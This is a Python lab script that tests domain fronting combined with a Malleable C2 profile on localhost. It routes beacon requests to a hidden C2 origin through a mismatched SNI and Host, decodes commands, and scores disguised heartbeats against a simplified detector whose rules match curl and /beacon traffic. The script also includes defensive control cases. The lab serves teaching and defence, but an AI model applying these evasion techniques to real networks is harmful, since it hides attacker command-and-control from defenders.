"""
域前置 + Malleable C2 Profile 端到端对照实验（纯标准库）。

跑一次会依次完成六组对照并落盘证据：
    A 直连 C2        —— 出站白名单阻断（本地策略模拟，非 iptables）
    B 正常访问 CDN   —— 通，但拿到的是假静态页，没有 C2 命令
    C 域前置         —— DNS/SNI=cdn-front.example, Host=c2.hidden.example，通且拿到命令
    D 现代 CDN 封堵  —— 开启 SNI≠Host 拒绝后，C 的请求被 403
    E SNI 用 C2 域名 —— 证书 SAN 不含该域名，TLS 握手阶段校验失败
    F 流量伪装对照   —— 裸心跳 vs Profile 心跳的检测器打分 + jitter 分布

运行：
    cd /Users/liyuhang/代码库/靶场/domain-fronting-lab
    /Users/liyuhang/.local/bin/python3.12 run.py

产物：
    evidence/domain_fronting_report.json  全量结构化结果
    evidence/domain_fronting_report.txt   人读汇总 + 环境信息
    evidence/edge_log.jsonl               边缘节点逐条日志（含真实 SNI 与 Host）

边界说明：
    本实验验证的是「TLS SNI / HTTP Host / 回源路由」三者分离这一机制本身，
    不证明当前公网 CDN 仍允许域前置（2018 年后主流 CDN 已封堵，见对照 D）。
    检测器是教学简化模型，不是真实 NDR/IDS。
"""

import base64
import datetime
import json
import os
import platform
import random
import socket
import ssl

import profile as prof
import server as srv

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
EVIDENCE_DIR = os.path.join(BASE_DIR, "evidence")
PROFILE_PATH = os.path.join(BASE_DIR, "profiles", "web_js.profile")
SEED = 42
ALLOWED_EGRESS = {"127.0.0.1:%d" % srv.FRONT_PORT}
DNS_MAP = {srv.FRONT_DOMAIN: "127.0.0.1", srv.C2_DOMAIN: "127.0.0.1"}


def send_tls(connect_host, connect_port, sni, http_host, path, headers=None,
             method="GET", body=None, ctx=None):
    """发起一次真 TLS 握手并发送原始 HTTP 请求，返回 (status, resp_headers, body)。"""
    ctx = ctx or srv.make_client_context()
    raw = ctx.wrap_socket(
        socket.create_connection((connect_host, connect_port), timeout=5),
        server_hostname=sni,
    )
    try:
        lines = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % http_host, "Connection: close"]
        for key, value in (headers or {}).items():
            lines.append("%s: %s" % (key, value))
        if body:
            lines.append("Content-Length: %d" % len(body))
        payload = ("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + (body or b"")
        raw.sendall(payload)
        chunks = []
        while True:
            chunk = raw.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    finally:
        raw.close()

    data = b"".join(chunks)
    head, _, resp_body = data.partition(b"\r\n\r\n")
    head_lines = head.split(b"\r\n")
    status = int(head_lines[0].split()[1])
    resp_headers = {}
    for line in head_lines[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            resp_headers[k.decode("latin-1").strip()] = v.decode("latin-1").strip()
    return status, resp_headers, resp_body.decode("utf-8", "replace")


def decode_profile_output(text, profile_obj):
    """把 server.output 包出来的响应还原成原始命令。"""
    spec = profile_obj.blocks["http-get"].server_spec
    body = text
    if spec.get("prepend") and body.startswith(spec["prepend"]):
        body = body[len(spec["prepend"]):]
    if spec.get("append") and body.endswith(spec["append"]):
        body = body[:-len(spec["append"])]
    padded = body + "=" * (-len(body) % 4)
    return base64.b64decode(padded).decode("utf-8", "replace")


def detector_score(features):
    """教学简化版流量检测器：只演示「特征越像普通 CDN 静态资源，分数越低」。"""
    score = 0
    hits = []
    rules = [
        ("suspicious_path", any(x in features["path"].lower() for x in ("/beacon", "/c2", "/gateway")), 40),
        ("non_browser_ua", features["user_agent"].startswith(("python-urllib", "curl", "")), 30),
        ("no_referer", not features.get("referer"), 15),
        ("plaintext_metadata", features.get("plaintext_metadata", False), 20),
        ("encoded_metadata", features.get("encoded_metadata", False), 5),
        ("fixed_interval", features.get("jitter_percent", 0) == 0, 20),
        ("unwrapped_response", not features.get("wrapped_response", False), 25),
    ]
    for name, matched, points in rules:
        if matched:
            score += points
            hits.append({"rule": name, "points": points})
    return {"score": score, "alert": score >= 60, "hits": hits}


def run_experiments():
    """执行全部对照并返回证据字典。"""
    p = prof.load_profile(PROFILE_PATH)
    ctx = srv.make_client_context()
    report = {
        "meta": {
            "generated_at": datetime.datetime.now().isoformat(timespec="seconds"),
            "python_version": platform.python_version(),
            "platform": platform.platform(),
            "seed": SEED,
            "dns_map_note": "本地以固定映射模拟 DNS 解析，不查询公网 DNS",
            "egress_note": "出站白名单由客户端策略函数模拟，非 iptables 实装",
            "allowed_egress": sorted(ALLOWED_EGRESS),
            "profile": p.summary(),
        },
        "cases": {},
        "edge_log": [],
    }

    # 组 A：直连 C2。出站策略只允许连 CDN 边缘端口，因此 9101 直接被策略拒绝。
    direct_target = "%s:%d" % (DNS_MAP[srv.C2_DOMAIN], srv.ORIGIN_PORT)
    report["cases"]["A_direct_c2"] = {
        "dns": srv.C2_DOMAIN + " -> " + DNS_MAP[srv.C2_DOMAIN],
        "sni": None,
        "http_host": srv.C2_DOMAIN,
        "allowed_by_egress": direct_target in ALLOWED_EGRESS,
        "outcome": "blocked_by_egress_policy",
        "c2_command_received": None,
    }

    # 组 B/C：起标准边缘（不封堵 SNI≠Host），分别测正常访问与域前置。
    stack = srv.Stack(p, reject_mismatch=False)
    try:
        uri, get_headers = p.build_get_request(b"beacon-id-001")
        status_b, _, body_b = send_tls(
            DNS_MAP[srv.FRONT_DOMAIN], srv.FRONT_PORT,
            srv.FRONT_DOMAIN, srv.FRONT_DOMAIN, uri,
            headers=get_headers, ctx=ctx,
        )
        report["cases"]["B_normal_front"] = {
            "dns": srv.FRONT_DOMAIN + " -> " + DNS_MAP[srv.FRONT_DOMAIN],
            "sni": srv.FRONT_DOMAIN,
            "http_host": srv.FRONT_DOMAIN,
            "status": status_b,
            "response_excerpt": body_b[:80],
            "c2_command_received": None,
            "note": "SNI 与 Host 一致，边缘按静态前端响应，未命中 C2 回源路由",
        }

        status_c, _, body_c = send_tls(
            DNS_MAP[srv.FRONT_DOMAIN], srv.FRONT_PORT,
            srv.FRONT_DOMAIN, srv.C2_DOMAIN, uri,
            headers=get_headers, ctx=ctx,
        )
        cmd_c = decode_profile_output(body_c, p) if "/* " in body_c else None
        post_uri, post_headers, post_body = p.build_post_request(b"uid=0(root) gid=0(root)")
        status_post, _, _ = send_tls(
            DNS_MAP[srv.FRONT_DOMAIN], srv.FRONT_PORT,
            srv.FRONT_DOMAIN, srv.C2_DOMAIN, post_uri,
            headers=post_headers, method="POST", body=post_body.encode("ascii"), ctx=ctx,
        )
        report["cases"]["C_domain_fronting"] = {
            "dns": srv.FRONT_DOMAIN + " -> " + DNS_MAP[srv.FRONT_DOMAIN],
            "sni": srv.FRONT_DOMAIN,
            "http_host": srv.C2_DOMAIN,
            "three_fields_separated": True,
            "status": status_c,
            "response_body": body_c.strip(),
            "c2_command_received": cmd_c,
            "post_status": status_post,
            "post_body": post_body,
            "origin_log": stack.origin.origin_log,
        }
        report["edge_log"].append({"phase": "C_open_front", "entries": list(stack.front.edge_log)})

        # 组 E：SNI 直接用 C2 域名，验证证书 SAN 校验会挡在 TLS 握手阶段。
        try:
            send_tls(
                DNS_MAP[srv.FRONT_DOMAIN], srv.FRONT_PORT,
                srv.C2_DOMAIN, srv.C2_DOMAIN, uri,
                headers=get_headers, ctx=ctx,
            )
            report["cases"]["E_sni_c2_cert_fail"] = {
                "sni": srv.C2_DOMAIN,
                "http_host": srv.C2_DOMAIN,
                "outcome": "unexpected_success",
            }
        except ssl.SSLCertVerificationError as exc:
            report["cases"]["E_sni_c2_cert_fail"] = {
                "sni": srv.C2_DOMAIN,
                "http_host": srv.C2_DOMAIN,
                "outcome": "tls_cert_verification_failed",
                "error_type": type(exc).__name__,
                "error_message": str(exc)[:220],
            }
    finally:
        stack.stop()

    # 组 D：现代 CDN 封堵策略（SNI != Host 直接 403）。
    stack_d = srv.Stack(p, reject_mismatch=True, front_port=srv.FRONT_PORT + 1)
    try:
        status_d, _, body_d = send_tls(
            DNS_MAP[srv.FRONT_DOMAIN], srv.FRONT_PORT + 1,
            srv.FRONT_DOMAIN, srv.C2_DOMAIN, uri,
            headers=get_headers, ctx=ctx,
        )
        report["cases"]["D_modern_cdn_block"] = {
            "sni": srv.FRONT_DOMAIN,
            "http_host": srv.C2_DOMAIN,
            "status": status_d,
            "response_excerpt": body_d[:120],
            "c2_command_received": None,
            "note": "模拟 2018 年后 CDN 拒绝 SNI 与 Host 不一致的请求",
        }
        report["edge_log"].append({"phase": "D_reject_mismatch", "entries": list(stack_d.front.edge_log)})
    finally:
        stack_d.stop()

    # 组 F：裸心跳 vs Profile 伪装心跳，加 jitter 分布实测。
    bare = {
        "path": "/beacon?id=1",
        "user_agent": "python-urllib/3.12",
        "referer": "",
        "plaintext_metadata": True,
        "encoded_metadata": False,
        "jitter_percent": 0,
        "wrapped_response": False,
    }
    disguised = {
        "path": uri,
        "user_agent": p.useragent,
        "referer": get_headers.get("Referer", ""),
        "plaintext_metadata": False,
        "encoded_metadata": True,
        "jitter_percent": p.jitter,
        "wrapped_response": True,
    }
    rng = random.Random(SEED)
    sleeps = [p.next_sleep_ms(rng) for _ in range(1000)]
    report["cases"]["F_profile_disguise"] = {
        "bare_heartbeat": {"request": bare, "detector": detector_score(bare)},
        "profile_heartbeat": {
            "request": disguised,
            "uri": uri,
            "headers": get_headers,
            "server_output": body_c.strip(),
            "detector": detector_score(disguised),
        },
        "jitter_distribution_ms": {
            "samples": len(sleeps),
            "min": min(sleeps),
            "max": max(sleeps),
            "mean": round(sum(sleeps) / len(sleeps), 1),
            "theoretical_min": int(p.sleeptime * (1 - p.jitter / 100.0)),
            "theoretical_max": int(p.sleeptime * (1 + p.jitter / 100.0)),
        },
        "detector_note": "教学简化模型，阈值 60；只用于对比特征明显度，不代表真实 NDR 检出率",
    }
    return report


def save_evidence(report):
    """把证据写成 JSON / TXT / JSONL 三份。"""
    os.makedirs(EVIDENCE_DIR, exist_ok=True)
    json_path = os.path.join(EVIDENCE_DIR, "domain_fronting_report.json")
    txt_path = os.path.join(EVIDENCE_DIR, "domain_fronting_report.txt")
    jsonl_path = os.path.join(EVIDENCE_DIR, "edge_log.jsonl")

    with open(json_path, "w", encoding="utf-8") as fh:
        json.dump(report, fh, ensure_ascii=False, indent=2)

    with open(jsonl_path, "w", encoding="utf-8") as fh:
        for phase in report["edge_log"]:
            for entry in phase["entries"]:
                fh.write(json.dumps({"phase": phase["phase"], **entry}, ensure_ascii=False) + "\n")

    c = report["cases"]
    f = c["F_profile_disguise"]
    lines = [
        "域前置 + Malleable C2 Profile 对照实验",
        "时间: %s | Python: %s | %s | seed=%d" % (
            report["meta"]["generated_at"], report["meta"]["python_version"],
            report["meta"]["platform"], report["meta"]["seed"]),
        "",
        "A 直连 C2        : %s" % c["A_direct_c2"]["outcome"],
        "B 正常访问 CDN   : status=%s, 未拿到 C2 命令" % c["B_normal_front"]["status"],
        "C 域前置         : status=%s, SNI=%s, Host=%s, 命令=%s, POST=%s" % (
            c["C_domain_fronting"]["status"], c["C_domain_fronting"]["sni"],
            c["C_domain_fronting"]["http_host"], c["C_domain_fronting"]["c2_command_received"],
            c["C_domain_fronting"]["post_status"]),
        "D 现代 CDN 封堵  : status=%s, %s" % (
            c["D_modern_cdn_block"]["status"], c["D_modern_cdn_block"]["response_excerpt"]),
        "E SNI 用 C2 域名 : %s (%s)" % (
            c["E_sni_c2_cert_fail"]["outcome"], c["E_sni_c2_cert_fail"].get("error_type", "")),
        "",
        "F 流量伪装对照（教学简化检测器，阈值 60）:",
        "  裸心跳     : %d 分, alert=%s" % (
            f["bare_heartbeat"]["detector"]["score"], f["bare_heartbeat"]["detector"]["alert"]),
        "  Profile心跳: %d 分, alert=%s" % (
            f["profile_heartbeat"]["detector"]["score"], f["profile_heartbeat"]["detector"]["alert"]),
        "  jitter 实测: %d~%d ms (理论 %d~%d ms, 均值 %.1f)" % (
            f["jitter_distribution_ms"]["min"], f["jitter_distribution_ms"]["max"],
            f["jitter_distribution_ms"]["theoretical_min"],
            f["jitter_distribution_ms"]["theoretical_max"],
            f["jitter_distribution_ms"]["mean"]),
        "",
        "边界: 本地验证 SNI/Host/回源分离机制；不证明公网 CDN 仍可用域前置；检测器为教学模型。",
    ]
    with open(txt_path, "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")
    return json_path, txt_path, jsonl_path


def main():
    report = run_experiments()
    paths = save_evidence(report)
    c = report["cases"]
    f = c["F_profile_disguise"]
    print("A 直连 C2       :", c["A_direct_c2"]["outcome"])
    print("B 正常访问 CDN  :", c["B_normal_front"]["status"], "无 C2 命令")
    print("C 域前置        :", c["C_domain_fronting"]["status"],
          "SNI=%s Host=%s 命令=%s POST=%s" % (
              c["C_domain_fronting"]["sni"], c["C_domain_fronting"]["http_host"],
              c["C_domain_fronting"]["c2_command_received"], c["C_domain_fronting"]["post_status"]))
    print("D 现代 CDN 封堵 :", c["D_modern_cdn_block"]["status"])
    print("E SNI 用 C2     :", c["E_sni_c2_cert_fail"]["outcome"],
          c["E_sni_c2_cert_fail"].get("error_type", ""))
    print("F 检测器分数    : 裸心跳 %d -> Profile %d" % (
        f["bare_heartbeat"]["detector"]["score"], f["profile_heartbeat"]["detector"]["score"]))
    print("证据落盘        :", ", ".join(paths))


if __name__ == "__main__":
    main()
